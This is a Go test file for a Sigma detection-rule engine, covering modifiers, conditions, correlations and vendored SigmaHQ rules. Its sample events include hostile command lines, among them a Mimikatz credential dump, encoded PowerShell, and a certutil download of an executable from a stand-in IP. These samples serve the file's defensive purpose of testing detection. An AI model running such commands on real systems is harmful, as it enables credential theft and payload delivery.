package sigma

import (
	"errors"
	"strings"
	"testing"
)

type fields map[string]string

func (f fields) Get(k string) (string, bool) { v, ok := f[k]; return v, ok }

func mustRule(t *testing.T, y string) *Rule {
	t.Helper()
	rs, err := ParseRules([]byte(y))
	if err != nil {
		t.Fatal(err)
	}
	if len(rs) != 1 {
		t.Fatalf("want 1 rule, got %d", len(rs))
	}
	return rs[0]
}

const base = `
title: t
id: 00000000-0000-0000-0000-000000000001
logsource: {category: process_creation, product: windows}
`

func TestModifiers(t *testing.T) {
	cases := []struct {
		det   string
		ev    fields
		match bool
	}{
		{"sel: {Image|endswith: '\\whoami.exe'}\n  condition: sel", fields{"Image": `C:\Windows\System32\WHOAMI.EXE`}, true},
		{"sel: {Image|endswith: '\\whoami.exe'}\n  condition: sel", fields{"Image": `C:\whoami.exe.bak`}, false},
		{"sel: {CommandLine|contains: 'sekurlsa::'}\n  condition: sel", fields{"CommandLine": "mimi SEKURLSA::logonpasswords"}, true},
		{"sel: {CommandLine|startswith: 'powershell'}\n  condition: sel", fields{"CommandLine": "PowerShell -enc AAA"}, true},
		{"sel: {CommandLine|contains|all: ['-enc', 'hidden']}\n  condition: sel", fields{"CommandLine": "powershell -w hidden -enc AA"}, true},
		{"sel: {CommandLine|contains|all: ['-enc', 'hidden']}\n  condition: sel", fields{"CommandLine": "powershell -enc AA"}, false},
		{"sel: {CommandLine|re: '-e(nc|ncodedcommand)? [A-Za-z0-9+/=]{20,}'}\n  condition: sel", fields{"CommandLine": "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi"}, true},
		{"sel: {SourceIp|cidr: '10.0.0.0/8'}\n  condition: sel", fields{"SourceIp": "10.4.5.6"}, true},
		{"sel: {SourceIp|cidr: '10.0.0.0/8'}\n  condition: sel", fields{"SourceIp": "11.4.5.6"}, false},
		{"sel: {SourceIp|cidr: '10.0.0.0/8'}\n  condition: sel", fields{"SourceIp": "not-an-ip"}, false},
		{"sel: {bytes|gt: 1000000}\n  condition: sel", fields{"bytes": "5000000"}, true},
		{"sel: {bytes|gt: 1000000}\n  condition: sel", fields{"bytes": "999"}, false},
		{"sel: {bytes|lte: 10}\n  condition: sel", fields{"bytes": "10"}, true},
		{"sel: {EventID: 4625}\n  condition: sel", fields{"EventID": "4625"}, true},
		{"sel: {EventID: [4624, 4625]}\n  condition: sel", fields{"EventID": "4624"}, true},
		{"sel: {Image: '*\\rundll32.exe'}\n  condition: sel", fields{"Image": `C:\x\RunDll32.exe`}, true},
		{"sel: {User: 'adm?n'}\n  condition: sel", fields{"User": "admin"}, true},
		{"sel: {ParentImage: null}\n  condition: sel", fields{"Image": "x"}, true},
		{"sel: {ParentImage: null}\n  condition: sel", fields{"ParentImage": "y"}, false},
		{"sel: {ParentImage|exists: true}\n  condition: sel", fields{"ParentImage": "y"}, true},
		{"sel: {ParentImage|exists: false}\n  condition: sel", fields{"ParentImage": "y"}, false},
		{"sel: {Image: 'a\\*b'}\n  condition: sel", fields{"Image": "a*b"}, true},
		{"sel: {Image: 'a\\*b'}\n  condition: sel", fields{"Image": "axxb"}, false},
		{"sel: {Missing: 'x'}\n  condition: sel", fields{}, false},
	}
	for i, c := range cases {
		r := mustRule(t, base+"detection:\n  "+c.det)
		if got := r.Match(c.ev); got != c.match {
			t.Errorf("case %d (%s): match=%v want %v", i, c.det, got, c.match)
		}
	}
}

func TestWindash(t *testing.T) {
	r := mustRule(t, base+"detection:\n  sel: {CommandLine|windash|contains: [' -decode ']}\n  condition: sel\n")
	for _, cl := range []string{"certutil -decode a b", "certutil /decode a b", "certutil \u2013decode a b"} {
		if !r.Match(fields{"CommandLine": cl}) {
			t.Errorf("windash missed %q", cl)
		}
	}
	if r.Match(fields{"CommandLine": "certutil decode a b"}) {
		t.Error("windash matched without any dash")
	}
}

func TestSelectionShapes(t *testing.T) {
	r := mustRule(t, base+`detection:
  any_tool:
    - Image|endswith: '\psexec.exe'
    - OriginalFileName: 'psexec.c'
  kw:
    - 'Invoke-Mimikatz'
  condition: any_tool or kw
`)
	if !r.Match(fields{"OriginalFileName": "PsExec.c"}) {
		t.Fatal("list-of-maps should OR")
	}
	if !r.Match(fields{"CommandLine": "powershell IEX (invoke-mimikatz)"}) {
		t.Fatal("keyword list should search message fields case-insensitively")
	}
	if r.Match(fields{"Image": "notepad.exe"}) {
		t.Fatal("false match")
	}
}

func TestConditions(t *testing.T) {
	r := mustRule(t, base+`detection:
  sel_a: {A: '1'}
  sel_b: {B: '1'}
  filter_x: {X: '1'}
  condition: (sel_a or sel_b) and not filter_x
`)
	for ev, want := range map[string]bool{"A": true, "B": true, "AX": false, "": false} {
		f := fields{}
		for _, c := range ev {
			f[string(c)] = "1"
		}
		if r.Match(f) != want {
			t.Errorf("%q: want %v", ev, want)
		}
	}
}

func TestQuantifiers(t *testing.T) {
	one := mustRule(t, base+"detection:\n  sel_1: {A: '1'}\n  sel_2: {B: '1'}\n  condition: 1 of sel_*\n")
	all := mustRule(t, base+"detection:\n  sel_1: {A: '1'}\n  sel_2: {B: '1'}\n  condition: all of sel_*\n")
	them := mustRule(t, base+"detection:\n  sel_1: {A: '1'}\n  sel_2: {B: '1'}\n  condition: all of them\n")
	if !one.Match(fields{"B": "1"}) || one.Match(fields{}) {
		t.Fatal("1 of")
	}
	if all.Match(fields{"A": "1"}) || !all.Match(fields{"A": "1", "B": "1"}) {
		t.Fatal("all of")
	}
	if !them.Match(fields{"A": "1", "B": "1"}) {
		t.Fatal("all of them")
	}
}

func TestPrecedenceAndBindsTighter(t *testing.T) {
	r := mustRule(t, base+"detection:\n  a: {A: '1'}\n  b: {B: '1'}\n  c: {C: '1'}\n  condition: a or b and c\n")
	if !r.Match(fields{"A": "1"}) {
		t.Fatal("a or (b and c) should match a alone")
	}
	if r.Match(fields{"B": "1"}) {
		t.Fatal("b without c must not match")
	}
}

func TestCompileErrors(t *testing.T) {
	bad := map[string]string{
		"unknown selection":    "sel: {A: 1}\n  condition: nope",
		"unbalanced":           "sel: {A: 1}\n  condition: (sel",
		"trailing":             "sel: {A: 1}\n  condition: sel sel",
		"unsupported modifier": "sel: {A|base64offset|contains: x}\n  condition: sel",
		"bad regex":            "sel: {A|re: '('}\n  condition: sel",
		"bad cidr":             "sel: {A|cidr: '10.0.0.0/33'}\n  condition: sel",
		"of matches nothing":   "sel: {A: 1}\n  condition: 1 of foo*",
		"numeric on text":      "sel: {A|gt: abc}\n  condition: sel",
	}
	for name, det := range bad {
		if _, err := ParseRules([]byte(base + "detection:\n  " + det + "\n")); err == nil {
			t.Errorf("%s: expected compile error", name)
		}
	}
	_, err := ParseRules([]byte(base + "detection:\n  sel: {A|expand: x}\n  condition: sel\n"))
	if !errors.Is(err, ErrUnsupported) {
		t.Fatalf("unsupported modifiers should wrap ErrUnsupported, got %v", err)
	}
}

func TestCorrelationParse(t *testing.T) {
	rs, err := ParseRules([]byte(`
title: failed logon
id: 11111111-1111-1111-1111-111111111111
name: failed_logon
logsource: {category: authentication}
detection:
  sel: {outcome: failure}
  condition: sel
---
title: brute force
id: 22222222-2222-2222-2222-222222222222
correlation:
  type: event_count
  rules: [failed_logon]
  group-by: [user]
  timespan: 5m
  condition: {gte: 10}
level: high
tags: [attack.credential_access, attack.t1110.001]
`))
	if err != nil {
		t.Fatal(err)
	}
	e, err := NewEngine(rs)
	if err != nil {
		t.Fatal(err)
	}
	c := e.Correlations()[0].Correlation
	if c.Window.Minutes() != 5 || c.Op != "gte" || c.Threshold != 10 {
		t.Fatalf("parsed %+v", c)
	}
	if e.Alerts(e.Rule("failed_logon")) {
		t.Fatal("rules referenced by a correlation should not alert alone by default")
	}
	if got := e.Correlations()[0].Techniques(); len(got) != 1 || got[0] != "T1110.001" {
		t.Fatalf("techniques %v", got)
	}
	if got := e.Correlations()[0].Tactics(); len(got) != 1 || got[0] != "credential_access" {
		t.Fatalf("tactics %v", got)
	}
}

func TestCorrelationErrors(t *testing.T) {
	for name, y := range map[string]string{
		"unknown ref": "title: c\nid: c1\ncorrelation: {type: event_count, rules: [nope], timespan: 5m, condition: {gte: 2}}\n",
		"bad type":    "title: c\nid: c1\ncorrelation: {type: ordered_magic, rules: [x], timespan: 5m, condition: {gte: 2}}\n",
		"no span":     "title: c\nid: c1\ncorrelation: {type: event_count, rules: [x], condition: {gte: 2}}\n",
		"vc no field": "title: c\nid: c1\ncorrelation: {type: value_count, rules: [x], timespan: 5m, condition: {gte: 2}}\n",
		"cycle": "title: a\nid: ca\ncorrelation: {type: event_count, rules: [cb], timespan: 5m, condition: {gte: 2}}\n---\n" +
			"title: b\nid: cb\ncorrelation: {type: event_count, rules: [ca], timespan: 5m, condition: {gte: 2}}\n",
	} {
		rs, err := ParseRules([]byte(y))
		if err == nil {
			_, err = NewEngine(rs)
		}
		if err == nil {
			t.Errorf("%s: expected error", name)
		}
	}
}

func TestEngineIndexesByLogsource(t *testing.T) {
	rs, _ := ParseRules([]byte(`
title: win proc
id: a1
logsource: {category: process_creation, product: windows}
detection: {sel: {Image|endswith: 'x.exe'}, condition: sel}
---
title: any proc
id: a2
logsource: {category: process_creation}
detection: {sel: {Image|endswith: 'x.exe'}, condition: sel}
---
title: linux proc
id: a3
logsource: {category: process_creation, product: linux}
detection: {sel: {Image|endswith: 'x.exe'}, condition: sel}
`))
	e, err := NewEngine(rs)
	if err != nil {
		t.Fatal(err)
	}
	hits := e.Match(Source{Category: "process_creation", Product: "windows"}, fields{"Image": `c:\x.exe`})
	var ids []string
	for _, h := range hits {
		ids = append(ids, h.ID)
	}
	if strings.Join(ids, ",") != "a1,a2" {
		t.Fatalf("hits %v", ids)
	}
	if n := len(e.Match(Source{Category: "process_creation"}, fields{"Image": "x.exe"})); n != 1 {
		t.Fatalf("event without product should only hit product-less rules, got %d", n)
	}
}

func TestVendoredSigmaHQRulesCompileAndMatch(t *testing.T) {
	rs, err := LoadDir("../../../rules/sigmahq")
	if err != nil {
		t.Fatal(err)
	}
	if len(rs) < 5 {
		t.Fatalf("expected the vendored SigmaHQ rules, got %d", len(rs))
	}
	e, err := NewEngine(rs)
	if err != nil {
		t.Fatal(err)
	}
	win := Source{Category: "process_creation", Product: "windows"}
	cases := []struct {
		f    fields
		want string
	}{
		{fields{"Image": `C:\Tools\m.exe`, "CommandLine": `m.exe "privilege::debug" "sekurlsa::logonpasswords" exit`}, "Mimikatz"},
		{fields{"Image": `C:\Windows\System32\certutil.exe`, "CommandLine": `certutil.exe -urlcache -split -f http://203.0.113.9/p.exe p.exe`}, "Certutil"},
	}
	for _, c := range cases {
		hits := e.Match(win, c.f)
		found := false
		for _, h := range hits {
			if strings.Contains(h.Title, c.want) {
				found = true
			}
		}
		if !found {
			t.Errorf("no %s rule matched %v (hits %d)", c.want, c.f, len(hits))
		}
	}
	aws := Source{Product: "aws", Service: "cloudtrail"}
	hits := e.Match(aws, fields{"eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging"})
	if len(hits) == 0 {
		t.Fatal("CloudTrail StopLogging should match the SigmaHQ rule")
	}
	if len(e.Match(win, fields{"Image": `C:\Windows\notepad.exe`, "CommandLine": "notepad.exe a.txt"})) != 0 {
		t.Fatal("benign process matched a SigmaHQ rule")
	}
}

func BenchmarkMatchSigmaHQ(b *testing.B) {
	rs, _ := LoadDir("../../../rules/sigmahq")
	e, _ := NewEngine(rs)
	win := Source{Category: "process_creation", Product: "windows"}
	f := fields{"Image": `C:\Windows\System32\cmd.exe`, "CommandLine": "cmd.exe /c dir C:\\Users"}
	b.ReportAllocs()
	for i := 0; i < b.N; i++ {
		e.Match(win, f)
	}
}

func TestConditionListMeansOr(t *testing.T) {
	r := mustRule(t, base+"detection:\n  a: {A: '1'}\n  b: {B: '1'}\n  condition: [a, b]\n")
	if !r.Match(fields{"B": "1"}) || r.Match(fields{}) {
		t.Fatal("a list of conditions is an OR")
	}
}

func TestEqualityIsCaseInsensitive(t *testing.T) {
	r := mustRule(t, base+"detection:\n  sel: {eventName: StopLogging}\n  condition: sel\n")
	if !r.Match(fields{"eventName": "stoplogging"}) {
		t.Fatal("Sigma string equality is case-insensitive")
	}
}

func TestRegexIsCaseSensitive(t *testing.T) {
	r := mustRule(t, base+"detection:\n  sel: {CommandLine|re: 'Invoke-[A-Z]'}\n  condition: sel\n")
	if r.Match(fields{"CommandLine": "invoke-x"}) || !r.Match(fields{"CommandLine": "Invoke-X"}) {
		t.Fatal("re modifier follows regex semantics (case-sensitive)")
	}
}

func TestKeywordsIgnoreUnrelatedFields(t *testing.T) {
	r := mustRule(t, base+"detection:\n  kw: ['mimikatz']\n  condition: kw\n")
	if r.Match(fields{"User": "mimikatz-fan"}) {
		t.Fatal("keyword search covers message-like fields only")
	}
}

func TestTacticTagsNormalised(t *testing.T) {
	r := mustRule(t, base+"tags: [attack.credential-access, attack.t1003.001, attack.g0016]\ndetection:\n  sel: {A: 1}\n  condition: sel\n")
	if tac := r.Tactics(); len(tac) != 1 || tac[0] != "credential_access" {
		t.Fatalf("tactics %v (hyphenated SigmaHQ tags must normalise; group tags are not tactics)", tac)
	}
}

func TestNumericCompareOnNonNumberIsFalse(t *testing.T) {
	r := mustRule(t, base+"detection:\n  sel: {bytes|gte: 10}\n  condition: sel\n")
	if r.Match(fields{"bytes": "lots"}) {
		t.Fatal("non-numeric values never satisfy numeric modifiers")
	}
}
